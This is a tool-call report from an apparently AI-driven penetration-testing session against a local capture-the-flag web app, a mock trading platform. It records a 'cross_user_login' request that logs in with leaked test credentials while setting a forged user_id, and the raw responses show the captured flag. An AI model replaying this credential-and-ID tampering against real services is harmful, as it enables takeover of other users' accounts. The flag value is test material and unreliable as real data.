# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MquKJNSexEKwKWAeDAmmVUyYAi
- **Identifier**: cross_user_login

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    password: test
    user_id: "10001"
    username: test
fuzztag: true
https: auto
keyword: dashboard
max-body-size: 4096
max-requests: 6
method: POST
query: {}
redirect-times: 3
runtime_id: 7edcb319-f653-4dfe-90b8-9bc0d39ee367
timeout: 10
url: http://127.0.0.1:32842/password/{{list::row(test|flag)}}
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1886,
      "duration_ms": 48,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "dashboard",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  51 |                 \u003cdiv class=\"card\"\u003e\n  52 |                     \u003cdiv class=\"card-body\"\u003e\n  53 |                         \u003ch5 class=\"card-title\"\u003eWelcome, Flag flag{c4dd1b56-5d9f-4779-80e2-065f3aaa8665}\u003c/h5\u003e\n  54 \u003e                         \u003cp class=\"card-text\"\u003eThis is your dashboard.\u003c/p\u003e\n                                                                  ^~~~~~~~~~   \n  55 |                     \u003c/div\u003e\n  56 |                 \u003c/div\u003e\n  57 |             \u003c/div\u003e\n"
      ],
      "path": "/password/test",
      "preview_truncated": false,
      "redirect_count": 1,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32842\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nReferer: http://127.0.0.1:32842/password/test\r\nCookie: session=eyJ1c2VyX2lkIjoiMTAwMDEifQ.aw4p9Q.W3kQqmelwlTPlgTS2NhO_MF3-C8\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 305,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 01:59:17 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 1886\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eDashboard - Trading Platform\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #2c3e50;\n            color: #ffffff;\n        }\n        .card {\n            background-color: #34495e;\n            color: #ffffff;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-dark bg-dark\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003ca class=\"navbar-brand\" href=\"#\"\u003eTrading Platform\u003c/a\u003e\n            \u003cbutton class=\"navbar-toggler\" type=\"button\" data-toggle=\"collapse\" data-target=\"#navbarNav\" aria-controls=\"navbarNav\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n            \u003c/button\u003e\n            \u003cdiv class=\"collapse navbar-collapse\" id=\"navbarNav\"\u003e\n                \u003cul class=\"navbar-nav ml-auto\"\u003e\n                    \u003cli class=\"nav-item\"\u003e\n                        \u003cform action=\"/logout\" method=\"post\"\u003e\n                            \u003cbutton type=\"submit\" class=\"btn btn-success\"\u003eLogout\u003c/button\u003e\n                        \u003c/form\u003e\n                    \u003c/li\u003e\n                \u003c/ul\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/nav\u003e\n    \u003cdiv class=\"container mt-3\"\u003e\n        \u003cdiv class=\"row justify-content-center\"\u003e\n            \u003cdiv class=\"col-md-6\"\u003e\n                \u003ch2 class=\"text-center mb-4\"\u003eDashboard\u003c/h2\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eWelcome, Flag flag{c4dd1b56-5d9f-4779-80e2-065f3aaa8665}\u003c/h5\u003e\n                        \u003cp class=\"card-text\"\u003eThis is your dashboard.\u003c/p\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-798108328.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 01:59:17 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 1886\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eDashboard - Trading Platform\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #2c3e50;\n            color: #ffffff;\n        }\n        .card {\n            background-color: #34495e;\n            color: #ffffff;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-dark bg-dark\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003ca class=\"navbar-brand\" href=\"#\"\u003eTrading Platform\u003c/a\u003e\n            \u003cbutton class=\"navbar-toggler\" type=\"button\" data-toggle=\"collapse\" data-target=\"#navbarNav\" aria-controls=\"navbarNav\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n            \u003c/button\u003e\n            \u003cdiv class=\"collapse navbar-collapse\" id=\"navbarNav\"\u003e\n                \u003cul class=\"navbar-nav ml-auto\"\u003e\n                    \u003cli class=\"nav-item\"\u003e\n                        \u003cform action=\"/logout\" method=\"post\"\u003e\n                            \u003cbutton type=\"submit\" class=\"btn btn-success\"\u003eLogout\u003c/button\u003e\n                        \u003c/form\u003e\n                    \u003c/li\u003e\n                \u003c/ul\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/nav\u003e\n    \u003cdiv class=\"container mt-3\"\u003e\n        \u003cdiv class=\"row justify-content-center\"\u003e\n            \u003cdiv class=\"col-md-6\"\u003e\n                \u003ch2 class=\"text-center mb-4\"\u003eDashboard\u003c/h2\u003e\n                \u003cdiv class=\"card\"\u003e\n                    \u003cdiv class=\"card-body\"\u003e\n                        \u003ch5 class=\"card-title\"\u003eWelcome, Flag flag{c4dd1b56-5d9f-4779-80e2-065f3aaa8665}\u003c/h5\u003e\n                        \u003cp class=\"card-text\"\u003eThis is your dashboard.\u003c/p\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 2130,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32842/password/test"
    },
    {
      "artifact_error": null,
      "body_size": 1291,
      "duration_ms": 51,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "dashboard",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/password/flag",
      "preview_truncated": false,
      "redirect_count": 1,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /?error=Incorrect+password HTTP/1.1\r\nHost: 127.0.0.1:32842\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nReferer: http://127.0.0.1:32842/password/flag\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 242,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 01:59:17 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 1291\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin - Trading Platform\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #2c3e50;\n            color: #ffffff;\n        }\n        .card {\n            background-color: #34495e;\n            color: #ffffff;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container mt-5\"\u003e\n        \u003cdiv class=\"row justify-content-center\"\u003e\n            \u003cdiv class=\"col-md-6\"\u003e\n                \u003ch2 class=\"text-center mb-4\"\u003eTrading Platform\u003c/h2\u003e\n                \n                    \u003cdiv class=\"alert alert-danger\" role=\"alert\"\u003eIncorrect password\u003c/div\u003e\n                \n                \u003cform method=\"POST\"\u003e\n                    \u003cdiv class=\"form-group\"\u003e\n                        \u003clabel for=\"username\"\u003eUsername\u003c/label\u003e\n                        \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\" required\u003e\n                    \u003c/div\u003e\n                    \u003cbutton type=\"submit\" class=\"btn btn-success btn-block\"\u003eLogin\u003c/button\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2447797191.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 01:59:17 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 1291\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin - Trading Platform\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #2c3e50;\n            color: #ffffff;\n        }\n        .card {\n            background-color: #34495e;\n            color: #ffffff;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container mt-5\"\u003e\n        \u003cdiv class=\"row justify-content-center\"\u003e\n            \u003cdiv class=\"col-md-6\"\u003e\n                \u003ch2 class=\"text-center mb-4\"\u003eTrading Platform\u003c/h2\u003e\n                \n                    \u003cdiv class=\"alert alert-danger\" role=\"alert\"\u003eIncorrect password\u003c/div\u003e\n                \n                \u003cform method=\"POST\"\u003e\n                    \u003cdiv class=\"form-group\"\u003e\n                        \u003clabel for=\"username\"\u003eUsername\u003c/label\u003e\n                        \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\" required\u003e\n                    \u003c/div\u003e\n                    \u003cbutton type=\"submit\" class=\"btn btn-success btn-block\"\u003eLogin\u003c/button\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 1528,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32842/password/flag"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2562603748.txt",
  "request_completed_count": 2,
  "request_count": 2,
  "request_sent_count": 2,
  "response_received_count": 2,
  "status_code_distribution": {
    "200": 2
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 2 requests, concurrent=5 ===
[info] [1/2] http://127.0.0.1:32842/password/test -> status=200, body=1886 bytes, duration=48ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/2] http://127.0.0.1:32842/password/flag -> status=200, body=1291 bytes, duration=51ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2562603748.txt
[info] === Batch Request Summary ===
Total: 2, Sent: 2, Responses: 2, Filtered: 0, Transport errors: 0
Status distribution: map[200:2]

--- Request #1 ---
URL: http://127.0.0.1:32842/password/test
Path: /password/test
HTTPS: false
Status: 200
Size: 1886 bytes
Duration: 48ms
request #1 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32842
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32842/password/test
Cookie: session=eyJ1c2VyX2lkIjoiMTAwMDEifQ.aw4p9Q.W3kQqmelwlTPlgTS2NhO_MF3-C8


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-798108328.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 01:59:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 1886

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Dashboard - Trading Platform</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #2c3e50;
            color: #ffffff;
        }
        .card {
            background-color: #34495e;
            color: #ffffff;
        }
    </style>
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <div class="container">
            <a class="navbar-brand" href="#">Trading Platform</a>
            <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
                <span class="navbar-toggler-icon"></span>
            </button>
            <div class="collapse navbar-collapse" id="navbarNav">
                <ul class="navbar-nav ml-auto">
                    <li class="nav-item">
                        <form action="/logout" method="post">
                            <button type="submit" class="btn btn-success">Logout</button>
                        </form>
                    </li>
                </ul>
            </div>
        </div>
    </nav>
    <div class="container mt-3">
        <div class="row justify-content-center">
            <div class="col-md-6">
                <h2 class="text-center mb-4">Dashboard</h2>
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Welcome, Flag flag{c4dd1b56-5d9f-4779-80e2-065f3aaa8665}</h5>
                        <p class="card-text">This is your dashboard.</p>
                    </div>
                </div>
            </div>
        </div>
    </div>
</body>
</html>
Keyword Match [dashboard]:
  51 |                 <div class="card">
  52 |                     <div class="card-body">
  53 |                         <h5 class="card-title">Welcome, Flag flag{c4dd1b56-5d9f-4779-80e2-065f3aaa8665}</h5>
  54 >                         <p class="card-text">This is your dashboard.</p>
                                                                  ^~~~~~~~~~   
  55 |                     </div>
  56 |                 </div>
  57 |             </div>


--- Request #2 ---
URL: http://127.0.0.1:32842/password/flag
Path: /password/flag
HTTPS: false
Status: 200
Size: 1291 bytes
Duration: 51ms
request #2 packet (preview):
GET /?error=Incorrect+password HTTP/1.1
Host: 127.0.0.1:32842
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32842/password/flag


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2447797191.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 01:59:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 1291

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login - Trading Platform</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background-color: #2c3e50;
            color: #ffffff;
        }
        .card {
            background-color: #34495e;
            color: #ffffff;
        }
    </style>
</head>
<body>
    <div class="container mt-5">
        <div class="row justify-content-center">
            <div class="col-md-6">
                <h2 class="text-center mb-4">Trading Platform</h2>
                
                    <div class="alert alert-danger" role="alert">Incorrect password</div>
                
                <form method="POST">
                    <div class="form-group">
                        <label for="username">Username</label>
                        <input type="text" class="form-control" id="username" name="username" required>
                    </div>
                    <button type="submit" class="btn btn-success btn-block">Login</button>
                </form>
            </div>
        </div>
    </div>
</body>
</html>
Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /password/test | 200 | 1886 | 48ms | 
2 | /password/flag | 200 | 1291 | 51ms | 

[info] multi-packet summary: requests=2, sent=2, responses=2, filtered=0, errors=0, status=map[200:2]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/44_session_20261201_7edcb/task_react-http12700132842every_time_you_-3Mqquc6t/tool_calls/34_do_http_request_cross_user_login/manifest.json)
